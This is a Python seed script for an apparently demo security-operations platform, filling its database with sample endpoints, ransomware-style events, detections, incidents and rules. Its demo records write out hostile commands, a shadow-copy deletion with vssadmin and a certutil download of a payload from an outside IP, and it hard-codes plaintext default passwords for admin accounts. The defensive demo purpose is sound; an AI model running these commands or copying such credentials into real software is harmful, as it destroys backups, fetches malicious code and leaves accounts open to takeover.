from datetime import datetime, timedelta, timezone
import hashlib
from sqlalchemy.orm import Session

from auth import hash_password
from ml.pipeline import ml_pipeline
from models import (
    Role, User, Endpoint, ThreatDetection, BehavioralEvent, Incident,
    QuarantinedFile, DetectionRule, BackupSnapshot, Notification, ModelVersion, AuditLog
)


def seed_database(db: Session):
    if db.query(Role).first():
        admin_user = db.query(User).filter(User.username == "admin", User.full_name == "James Vance").first()
        if admin_user:
            admin_user.full_name = "Yash Jadhav"
            db.commit()
        return

    # 1. Roles
    roles = {
        "admin": Role(name="admin", description="Full SOC & system administration", permissions=["all"]),
        "analyst": Role(name="analyst", description="Threat hunting, scanning, and investigation", permissions=["read", "scan", "simulate", "investigate"]),
        "responder": Role(name="responder", description="Incident containment, quarantine, and recovery", permissions=["read", "contain", "quarantine", "recover"]),
        "viewer": Role(name="viewer", description="Read-only SOC visibility", permissions=["read"]),
    }
    for r in roles.values():
        db.add(r)
    db.flush()

    # 2. Users
    users = [
        User(
            username="admin",
            email="admin@cipherguard.ai",
            full_name="Yash Jadhav",
            hashed_password=hash_password("CipherGuard#2026"),
            role_id=roles["admin"].id,
        ),
        User(
            username="analyst",
            email="analyst@cipherguard.ai",
            full_name="Elena Rostova",
            hashed_password=hash_password("Analyst#2026"),
            role_id=roles["analyst"].id,
        ),
        User(
            username="responder",
            email="responder@cipherguard.ai",
            full_name="Marcus Chen",
            hashed_password=hash_password("Responder#2026"),
            role_id=roles["responder"].id,
        ),
    ]
    db.add_all(users)
    db.flush()

    now = datetime.now(timezone.utc)

    # 3. Endpoints (Demonstration telemetry)
    endpoints = [
        Endpoint(
            hostname="Finance-DB-01",
            ip_address="10.24.12.18",
            os_name="Windows Server",
            os_version="2022 Datacenter",
            agent_version="2.4.1",
            agent_status="online",
            health_status="critical",
            risk_score=87.4,
            suspicious_processes=3,
            department="Finance",
            is_demo=True,
            last_activity=now - timedelta(minutes=2),
        ),
        Endpoint(
            hostname="ENG-WS-042",
            ip_address="10.24.40.42",
            os_name="Windows 11",
            os_version="23H2",
            agent_version="2.4.1",
            agent_status="online",
            health_status="warning",
            risk_score=64.2,
            suspicious_processes=1,
            department="Engineering",
            is_demo=True,
            last_activity=now - timedelta(minutes=5),
        ),
        Endpoint(
            hostname="HR-FILE-SRV02",
            ip_address="10.24.18.9",
            os_name="Ubuntu Linux",
            os_version="24.04 LTS",
            agent_version="2.4.0",
            agent_status="online",
            health_status="healthy",
            risk_score=18.5,
            suspicious_processes=0,
            department="Human Resources",
            is_demo=True,
            last_activity=now - timedelta(minutes=1),
        ),
        Endpoint(
            hostname="EXEC-MBP-07",
            ip_address="10.24.55.107",
            os_name="macOS",
            os_version="15.1 Sequoia",
            agent_version="2.4.1",
            agent_status="online",
            health_status="healthy",
            risk_score=11.0,
            suspicious_processes=0,
            department="Executive",
            is_demo=True,
            last_activity=now - timedelta(minutes=4),
        ),
        Endpoint(
            hostname="PROD-API-03",
            ip_address="10.24.90.33",
            os_name="Debian Linux",
            os_version="12 Bookworm",
            agent_version="2.4.1",
            agent_status="online",
            health_status="warning",
            risk_score=48.0,
            suspicious_processes=1,
            department="Production",
            is_demo=True,
            last_activity=now - timedelta(minutes=7),
        ),
        Endpoint(
            hostname="LEGACY-NAS-01",
            ip_address="10.24.12.99",
            os_name="Windows Server",
            os_version="2019 Standard",
            agent_version="2.3.8",
            agent_status="isolated",
            health_status="isolated",
            risk_score=76.5,
            suspicious_processes=2,
            department="Storage",
            is_isolated=True,
            is_demo=True,
            last_activity=now - timedelta(minutes=18),
        ),
    ]
    db.add_all(endpoints)
    db.flush()

    # 4. Behavioral Events
    beh_events = [
        BehavioralEvent(
            endpoint_id=endpoints[0].id,
            event_type="shadow_copy_tamper",
            evidence_tier="confirmed",
            severity="Critical",
            process_name="vssadmin.exe",
            parent_process="powershell.exe",
            command_line="vssadmin.exe delete shadows /all /quiet",
            target_path="C:\\System Volume Information",
            files_affected=4,
            entropy_delta=0.1,
            anomaly_score=94.2,
            is_demo=True,
            timestamp=now - timedelta(minutes=14),
        ),
        BehavioralEvent(
            endpoint_id=endpoints[0].id,
            event_type="high_entropy_write",
            evidence_tier="observed",
            severity="Critical",
            process_name="svchost_upd.exe",
            parent_process="powershell.exe",
            command_line="svchost_upd.exe --threads 8 --target D:\\Finance\\Ledger",
            target_path="D:\\Finance\\Ledger\\Q4_2026.xlsx.locked",
            files_affected=42,
            entropy_delta=2.45,
            anomaly_score=91.8,
            is_demo=True,
            timestamp=now - timedelta(minutes=11),
        ),
        BehavioralEvent(
            endpoint_id=endpoints[0].id,
            event_type="mass_file_rename",
            evidence_tier="inferred",
            severity="High",
            process_name="svchost_upd.exe",
            parent_process="powershell.exe",
            command_line="rename *.xlsx -> *.xlsx.locked",
            target_path="D:\\Finance\\Ledger",
            files_affected=38,
            entropy_delta=1.88,
            anomaly_score=88.5,
            is_demo=True,
            timestamp=now - timedelta(minutes=9),
        ),
        BehavioralEvent(
            endpoint_id=endpoints[1].id,
            event_type="suspicious_process",
            evidence_tier="observed",
            severity="High",
            process_name="certutil.exe",
            parent_process="winword.exe",
            command_line="certutil -urlcache -split -f http://198.51.100.44/payload.bin",
            target_path="C:\\Users\\j.miller\\AppData\\Local\\Temp\\payload.bin",
            files_affected=1,
            entropy_delta=0.65,
            anomaly_score=74.0,
            is_demo=True,
            timestamp=now - timedelta(minutes=22),
        ),
        BehavioralEvent(
            endpoint_id=endpoints[4].id,
            event_type="mass_file_modify",
            evidence_tier="observed",
            severity="Medium",
            process_name="tar",
            parent_process="bash",
            command_line="tar -czf /tmp/backup_export.tar.gz /var/www/data",
            target_path="/var/www/data",
            files_affected=19,
            entropy_delta=0.92,
            anomaly_score=46.5,
            is_demo=True,
            timestamp=now - timedelta(minutes=35),
        ),
        BehavioralEvent(
            endpoint_id=endpoints[5].id,
            event_type="mass_file_rename",
            evidence_tier="confirmed",
            severity="Critical",
            process_name="locker_svc.exe",
            parent_process="cmd.exe",
            command_line="locker_svc.exe -silent -net",
            target_path="E:\\Shared\\Archive",
            files_affected=65,
            entropy_delta=2.71,
            anomaly_score=96.0,
            is_demo=True,
            timestamp=now - timedelta(minutes=52),
        ),
    ]
    db.add_all(beh_events)

    # 5. Threat Detections
    detections = [
        ThreatDetection(
            title="Unauthorized shadow copy deletion attempt",
            description="vssadmin.exe invoked by encoded PowerShell parent on Finance-DB-01",
            severity="Critical",
            source_type="behavioral",
            evidence_tier="confirmed",
            endpoint_id=endpoints[0].id,
            process_name="vssadmin.exe",
            mitre_technique="T1490 - Inhibit System Recovery",
            confidence=96.4,
            risk_score=94.2,
            status="active",
            is_demo=True,
            detected_at=now - timedelta(minutes=14),
        ),
        ThreatDetection(
            title="Anomalous high-entropy file transformation",
            description="42 financial spreadsheets rewritten with +2.45 entropy spike in 18 seconds",
            severity="Critical",
            source_type="early_warning",
            evidence_tier="inferred",
            endpoint_id=endpoints[0].id,
            process_name="svchost_upd.exe",
            mitre_technique="T1486 - Data Encrypted for Impact",
            confidence=92.1,
            risk_score=91.8,
            status="investigating",
            is_demo=True,
            detected_at=now - timedelta(minutes=11),
        ),
        ThreatDetection(
            title="Suspicious living-off-the-land download via Office",
            description="winword.exe spawned certutil.exe to fetch external binary",
            severity="High",
            source_type="behavioral",
            evidence_tier="observed",
            endpoint_id=endpoints[1].id,
            process_name="certutil.exe",
            mitre_technique="T1105 - Ingress Tool Transfer",
            confidence=84.5,
            risk_score=74.0,
            status="active",
            is_demo=True,
            detected_at=now - timedelta(minutes=22),
        ),
        ThreatDetection(
            title="Mass archive modification spike",
            description="Compressed archive generation triggered entropy watch threshold",
            severity="Medium",
            source_type="behavioral",
            evidence_tier="observed",
            endpoint_id=endpoints[4].id,
            process_name="tar",
            mitre_technique="T1560 - Archive Collected Data",
            confidence=61.0,
            risk_score=46.5,
            status="resolved",
            is_demo=True,
            detected_at=now - timedelta(minutes=35),
        ),
        ThreatDetection(
            title="Ransomware binary quarantined on LEGACY-NAS-01",
            description="Host isolated and locker_svc.exe neutralized after 65 rename events",
            severity="High",
            source_type="behavioral",
            evidence_tier="confirmed",
            endpoint_id=endpoints[5].id,
            process_name="locker_svc.exe",
            mitre_technique="T1486 - Data Encrypted for Impact",
            confidence=97.0,
            risk_score=96.0,
            status="contained",
            is_demo=True,
            detected_at=now - timedelta(minutes=52),
        ),
        ThreatDetection(
            title="Unusual outbound SMB probe",
            description="Port 445 scan detected from ENG-WS-042 toward Finance subnet",
            severity="Low",
            source_type="behavioral",
            evidence_tier="observed",
            endpoint_id=endpoints[1].id,
            process_name="nmap_lite.exe",
            mitre_technique="T1046 - Network Service Discovery",
            confidence=58.0,
            risk_score=28.0,
            status="resolved",
            is_demo=True,
            detected_at=now - timedelta(hours=2),
        ),
    ]
    db.add_all(detections)

    # 6. Incidents
    incidents = [
        Incident(
            incident_code="INC-2026-0142",
            title="Pre-Encryption Ransomware Sequence on Finance-DB-01",
            severity="Critical",
            status="Investigating",
            endpoint_id=endpoints[0].id,
            assigned_to="Elena Rostova",
            evidence=[
                "vssadmin.exe delete shadows /all /quiet (T1490)",
                "42 files modified with +2.45 Shannon entropy delta",
                "Extension append pattern *.xlsx.locked observed",
            ],
            attack_story=(
                "Anomalous process svchost_upd.exe spawned from powershell.exe attempted shadow copy deletion "
                "before initiating high-entropy writes in D:\\Finance\\Ledger. Early-warning engine escalated at 91.8 risk."
            ),
            recommendations=[
                "Approve host isolation for Finance-DB-01",
                "Quarantine svchost_upd.exe and capture memory dump",
                "Verify immutable backup snapshot fin-db-snap-20261130",
            ],
            timeline=[
                {"time": "14:27", "event": "Unauthorized shadow copy deletion attempt", "severity": "Critical"},
                {"time": "14:29", "event": "Anomalous high-entropy file writes detected by AI", "severity": "High"},
                {"time": "14:31", "event": "Early-warning alert escalated to SOC Tier-2", "severity": "Medium"},
                {"time": "14:33", "event": "Process suspension queued for human approval", "severity": "Low"},
            ],
            is_demo=True,
        ),
        Incident(
            incident_code="INC-2026-0139",
            title="Contained Locker Activity on LEGACY-NAS-01",
            severity="High",
            status="Contained",
            endpoint_id=endpoints[5].id,
            assigned_to="Marcus Chen",
            evidence=[
                "locker_svc.exe renamed 65 files in E:\\Shared\\Archive",
                "Endpoint network isolation approved and executed",
            ],
            attack_story=(
                "locker_svc.exe triggered mass-rename rules. Automated containment queued and approved by Marcus Chen, "
                "isolating LEGACY-NAS-01 within 45 seconds."
            ),
            recommendations=["Run post-incident recovery verification", "Rotate SMB service credentials"],
            timeline=[
                {"time": "13:10", "event": "Mass file rename spike detected", "severity": "Critical"},
                {"time": "13:11", "event": "Endpoint LEGACY-NAS-01 isolated", "severity": "Low"},
            ],
            is_demo=True,
        ),
    ]
    db.add_all(incidents)

    # 7. Quarantined Files
    q_files = [
        QuarantinedFile(
            filename="locker_svc.exe",
            original_path="E:\\Shared\\Archive\\locker_svc.exe",
            quarantine_path="data/quarantine/locker_svc.exe.q",
            sha256=hashlib.sha256(b"demo-locker-svc").hexdigest(),
            file_size=482304,
            detection_reason="Confirmed mass-rename ransomware binary (T1486)",
            severity="Critical",
            status="Quarantined",
            quarantined_by="Marcus Chen",
            approved_by="Yash Jadhav",
        ),
        QuarantinedFile(
            filename="invoice_2026.pdf.exe",
            original_path="C:\\Users\\j.miller\\Downloads\\invoice_2026.pdf.exe",
            quarantine_path="data/quarantine/invoice_2026.pdf.exe.q",
            sha256=hashlib.sha256(b"demo-double-ext").hexdigest(),
            file_size=194560,
            detection_reason="Masquerading double extension + packed PE section (.upx)",
            severity="High",
            status="Quarantined",
            quarantined_by="CipherGuard-Scanner",
            approved_by="Elena Rostova",
        ),
    ]
    db.add_all(q_files)

    # 8. Detection Rules
    rules = [
        DetectionRule(
            rule_id="CG-RULE-001",
            name="Mass File Modification Velocity",
            description="Triggers when a single process modifies more than threshold files within 60 seconds.",
            category="file_system",
            severity="High",
            threshold=25.0,
            enabled=True,
            mitre_technique="T1486",
        ),
        DetectionRule(
            rule_id="CG-RULE-002",
            name="High-Entropy File Transformation",
            description="Flags writes where Shannon entropy increases by more than threshold bits/byte.",
            category="entropy",
            severity="Critical",
            threshold=1.5,
            enabled=True,
            mitre_technique="T1486",
        ),
        DetectionRule(
            rule_id="CG-RULE-003",
            name="Shadow Copy & Backup Tampering",
            description="Detects vssadmin, wbadmin, or bcdedit commands targeting recovery snapshots.",
            category="recovery_inhibit",
            severity="Critical",
            threshold=1.0,
            enabled=True,
            mitre_technique="T1490",
        ),
        DetectionRule(
            rule_id="CG-RULE-004",
            name="Mass Extension Renaming",
            description="Detects rapid file renaming appending unfamiliar or known ransomware extensions.",
            category="file_system",
            severity="High",
            threshold=15.0,
            enabled=True,
            mitre_technique="T1486",
        ),
        DetectionRule(
            rule_id="CG-RULE-005",
            name="Suspicious Office-to-Shell Spawning",
            description="Flags Office applications spawning PowerShell, cmd, certutil, or mshta.",
            category="process_tree",
            severity="High",
            threshold=1.0,
            enabled=True,
            mitre_technique="T1059",
        ),
    ]
    db.add_all(rules)

    # 9. Backup Snapshots
    backups = [
        BackupSnapshot(
            snapshot_name="fin-db-snap-20261130-0600",
            endpoint_hostname="Finance-DB-01",
            size_gb=148.6,
            integrity_hash=hashlib.sha256(b"fin-db-snap-immutable").hexdigest(),
            integrity_status="Verified",
            readiness="Ready",
        ),
        BackupSnapshot(
            snapshot_name="nas-archive-snap-20261129-2200",
            endpoint_hostname="LEGACY-NAS-01",
            size_gb=512.0,
            integrity_hash=hashlib.sha256(b"nas-snap-immutable").hexdigest(),
            integrity_status="Verified",
            readiness="Ready",
        ),
        BackupSnapshot(
            snapshot_name="hr-files-snap-20261130-0400",
            endpoint_hostname="HR-FILE-SRV02",
            size_gb=84.2,
            integrity_hash=hashlib.sha256(b"hr-snap-immutable").hexdigest(),
            integrity_status="Verified",
            readiness="Ready",
        ),
    ]
    db.add_all(backups)

    # 10. Notifications
    notifs = [
        Notification(
            title="Critical Early-Warning: Finance-DB-01",
            message="Shadow copy tampering + high-entropy writes detected (Risk 91.8).",
            severity="Critical",
            link_module="early-warning",
        ),
        Notification(
            title="Human Approval Pending: Host Isolation",
            message="INC-2026-0142 recommends isolating Finance-DB-01.",
            severity="High",
            link_module="incidents",
        ),
        Notification(
            title="ML Pipeline Ready",
            message="CipherGuard-Static-RF v2.1 trained and validated.",
            severity="Low",
            link_module="ai-intelligence",
        ),
    ]
    db.add_all(notifs)

    # 11. Model Versions from actual ML pipeline evaluation
    eval_report = ml_pipeline.evaluation_report
    for m in eval_report.get("models", []):
        db.add(ModelVersion(
            name=f"CipherGuard {m['algorithm']}",
            algorithm=m["algorithm"],
            version="2.1.0",
            dataset_source="EMBER-aligned Synthetic Static Benchmark (1,200 samples)",
            is_active=(m["algorithm"] == "Random Forest"),
            metrics=m,
            confusion_matrix=m["confusion_matrix"],
        ))

    # 12. Initial Audit Log
    db.add(AuditLog(
        user_id=users[0].id,
        actor="system",
        action="SYSTEM_INITIALIZED",
        resource_type="platform",
        resource_id="cipherguard-v2",
        details="Initialized CipherGuard AI SOC database, RBAC roles, and ML detection models.",
    ))
    db.commit()
